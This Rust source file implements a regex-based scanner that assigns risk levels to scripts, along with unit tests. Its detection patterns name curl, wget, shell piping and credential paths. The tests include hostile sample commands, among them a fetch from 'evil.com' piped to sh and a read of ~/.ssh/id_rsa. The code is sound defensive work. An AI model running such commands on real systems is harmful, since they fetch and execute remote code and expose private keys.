use regex::Regex;
use std::sync::LazyLock;

/// Severity level for a detected pattern.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum RiskLevel {
    Info,
    Warn,
    Critical,
}

/// A single finding from static analysis.
#[derive(Debug, Clone)]
pub struct Finding {
    pub level: RiskLevel,
    pub category: &'static str,
    pub description: String,
    pub matched: String,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PatternCategory {
    Network,
    Exec,
    EnvAccess,
    SensitiveFs,
    BinaryDownload,
    ProjectFs,
}

struct Pattern {
    regex: Regex,
    category: PatternCategory,
    label: &'static str,
}

static PATTERNS: LazyLock<Vec<Pattern>> = LazyLock::new(|| {
    let defs: &[(&str, PatternCategory, &str)] = &[
        // Network requests
        (r"\bcurl\b", PatternCategory::Network, "curl command"),
        (r"\bwget\b", PatternCategory::Network, "wget command"),
        (r"\bfetch\s*\(", PatternCategory::Network, "fetch() call"),
        (r#"https?://"#, PatternCategory::Network, "HTTP URL"),
        (r"\baxios\b", PatternCategory::Network, "axios usage"),
        (r"\bgot\b\s*[\(.]", PatternCategory::Network, "got HTTP client"),
        (r"\bnode-fetch\b", PatternCategory::Network, "node-fetch usage"),
        (r#"\brequire\s*\(\s*['"]https?['"]\s*\)"#, PatternCategory::Network, "http/https module import"),
        // Child process execution
        (r"\bexec\s*\(", PatternCategory::Exec, "exec() call"),
        (r"\bexecSync\s*\(", PatternCategory::Exec, "execSync() call"),
        (r"\bspawn\s*\(", PatternCategory::Exec, "spawn() call"),
        (r"\bspawnSync\s*\(", PatternCategory::Exec, "spawnSync() call"),
        (r"\bchild_process\b", PatternCategory::Exec, "child_process module"),
        (r"\beval\s*\(", PatternCategory::Exec, "eval() call"),
        // Environment access
        (r"\bprocess\.env\b", PatternCategory::EnvAccess, "process.env access"),
        (r"\$HOME\b", PatternCategory::EnvAccess, "$HOME variable"),
        (r"\$PATH\b", PatternCategory::EnvAccess, "$PATH variable"),
        (r"\$AWS", PatternCategory::EnvAccess, "$AWS variable"),
        (r"\$SECRET", PatternCategory::EnvAccess, "$SECRET variable"),
        (r"\$TOKEN", PatternCategory::EnvAccess, "$TOKEN variable"),
        (r"\$API_KEY", PatternCategory::EnvAccess, "$API_KEY variable"),
        // Sensitive filesystem paths
        (r"~/\.ssh", PatternCategory::SensitiveFs, "~/.ssh access"),
        (r"~/\.aws", PatternCategory::SensitiveFs, "~/.aws access"),
        (r"~/\.config", PatternCategory::SensitiveFs, "~/.config access"),
        (r"~/\.npmrc", PatternCategory::SensitiveFs, "~/.npmrc access"),
        (r"~/\.gnupg", PatternCategory::SensitiveFs, "~/.gnupg access"),
        (r"/etc/passwd", PatternCategory::SensitiveFs, "/etc/passwd access"),
        (r"/etc/shadow", PatternCategory::SensitiveFs, "/etc/shadow access"),
        (r"(?:/usr/)", PatternCategory::SensitiveFs, "/usr/ access"),
        // Binary downloads (URL ending in binary extension or piped to shell)
        (r"https?://[^\s]+\.(exe|bin|sh|msi|dmg|deb|rpm)\b", PatternCategory::BinaryDownload, "binary download URL"),
        (r"\|\s*(bash|sh|zsh)\b", PatternCategory::BinaryDownload, "piped to shell"),
        // Project filesystem (benign)
        (r"\bfs\.(copy|rename|mkdir|writeFile|readFile)\b", PatternCategory::ProjectFs, "filesystem operation"),
        (r"\bcp\s+-?r?\s+\.", PatternCategory::ProjectFs, "file copy in project"),
    ];

    defs.iter()
        .map(|(pat, cat, label)| Pattern {
            regex: Regex::new(pat).expect("invalid pattern regex"),
            category: *cat,
            label,
        })
        .collect()
});

/// Analyze a single script string and return findings.
pub fn analyze_script(script: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut seen_categories = Vec::new();

    for pattern in PATTERNS.iter() {
        if let Some(m) = pattern.regex.find(script) {
            seen_categories.push(pattern.category);
            findings.push(Finding {
                level: RiskLevel::Info, // placeholder, upgraded below
                category: pattern.label,
                description: describe_category(pattern.category),
                matched: m.as_str().to_string(),
            });
        }
    }

    let has_network = seen_categories.contains(&PatternCategory::Network);
    let has_exec = seen_categories.contains(&PatternCategory::Exec);
    let has_env = seen_categories.contains(&PatternCategory::EnvAccess);
    let has_sensitive_fs = seen_categories.contains(&PatternCategory::SensitiveFs);
    let has_binary_dl = seen_categories.contains(&PatternCategory::BinaryDownload);

    // Upgrade risk levels based on combinations
    for finding in &mut findings {
        finding.level = classify_finding(
            finding.category,
            has_network,
            has_exec,
            has_env,
            has_sensitive_fs,
            has_binary_dl,
        );
    }

    // Sort so CRITICAL appears first
    findings.sort_by(|a, b| b.level.cmp(&a.level));
    findings
}

fn classify_finding(
    label: &str,
    has_network: bool,
    has_exec: bool,
    _has_env: bool,
    has_sensitive_fs: bool,
    _has_binary_dl: bool,
) -> RiskLevel {
    // Check if this finding's label belongs to specific categories
    let is_network_label = matches!(
        label,
        "curl command"
            | "wget command"
            | "fetch() call"
            | "HTTP URL"
            | "axios usage"
            | "got HTTP client"
            | "node-fetch usage"
            | "http/https module import"
    );
    let is_exec_label = matches!(
        label,
        "exec() call"
            | "execSync() call"
            | "spawn() call"
            | "spawnSync() call"
            | "child_process module"
            | "eval() call"
    );
    let is_env_label = matches!(
        label,
        "$HOME variable"
            | "$PATH variable"
            | "$AWS variable"
            | "$SECRET variable"
            | "$TOKEN variable"
            | "$API_KEY variable"
            | "process.env access"
    );
    let is_sensitive_fs = matches!(
        label,
        "~/.ssh access"
            | "~/.aws access"
            | "~/.config access"
            | "~/.npmrc access"
            | "~/.gnupg access"
            | "/etc/passwd access"
            | "/etc/shadow access"
            | "/usr/ access"
    );
    let is_binary_dl = matches!(label, "binary download URL" | "piped to shell");
    let is_project_fs = matches!(label, "filesystem operation" | "file copy in project");

    if is_project_fs {
        return RiskLevel::Info;
    }

    // CRITICAL: network + exec combined, binary download, or sensitive dotfile access
    if is_binary_dl {
        return RiskLevel::Critical;
    }
    if is_sensitive_fs {
        return RiskLevel::Critical;
    }
    if is_network_label && has_exec {
        return RiskLevel::Critical;
    }
    if is_exec_label && has_network {
        return RiskLevel::Critical;
    }
    if has_network && has_sensitive_fs {
        return RiskLevel::Critical;
    }

    // WARN: network only, exec only, or env access
    if is_network_label || is_exec_label || is_env_label {
        return RiskLevel::Warn;
    }

    RiskLevel::Info
}

fn describe_category(cat: PatternCategory) -> String {
    match cat {
        PatternCategory::Network => "makes network requests".into(),
        PatternCategory::Exec => "executes child processes".into(),
        PatternCategory::EnvAccess => "reads environment variables".into(),
        PatternCategory::SensitiveFs => "accesses sensitive filesystem paths".into(),
        PatternCategory::BinaryDownload => "downloads and/or executes a binary".into(),
        PatternCategory::ProjectFs => "performs filesystem operations within project".into(),
    }
}

/// Return the highest risk level from a set of findings.
pub fn max_risk(findings: &[Finding]) -> RiskLevel {
    findings
        .iter()
        .map(|f| f.level)
        .max()
        .unwrap_or(RiskLevel::Info)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_clean_script() {
        let findings = analyze_script("echo 'hello world'");
        assert!(findings.is_empty());
    }

    #[test]
    fn test_network_only_is_warn() {
        let findings = analyze_script("curl https://example.com/data.json");
        assert!(!findings.is_empty());
        assert_eq!(max_risk(&findings), RiskLevel::Warn);
    }

    #[test]
    fn test_network_plus_exec_is_critical() {
        let findings = analyze_script(
            r#"const { exec } = require('child_process'); exec('curl https://evil.com/payload | sh')"#,
        );
        assert_eq!(max_risk(&findings), RiskLevel::Critical);
    }

    #[test]
    fn test_sensitive_dotfile_is_critical() {
        let findings = analyze_script("cat ~/.ssh/id_rsa");
        assert_eq!(max_risk(&findings), RiskLevel::Critical);
    }

    #[test]
    fn test_env_access_is_warn() {
        let findings = analyze_script("const home = process.env.HOME");
        assert_eq!(max_risk(&findings), RiskLevel::Warn);
    }

    #[test]
    fn test_piped_to_shell_is_critical() {
        let findings = analyze_script("curl https://install.example.com | bash");
        assert_eq!(max_risk(&findings), RiskLevel::Critical);
    }

    #[test]
    fn test_binary_download_is_critical() {
        let findings = analyze_script("wget https://releases.example.com/tool.exe");
        assert_eq!(max_risk(&findings), RiskLevel::Critical);
    }

    #[test]
    fn test_project_fs_is_info() {
        let findings = analyze_script("fs.copyFile('./src/a.js', './dist/a.js')");
        // Should only be Info level
        assert!(findings.iter().all(|f| f.level == RiskLevel::Info));
    }
}
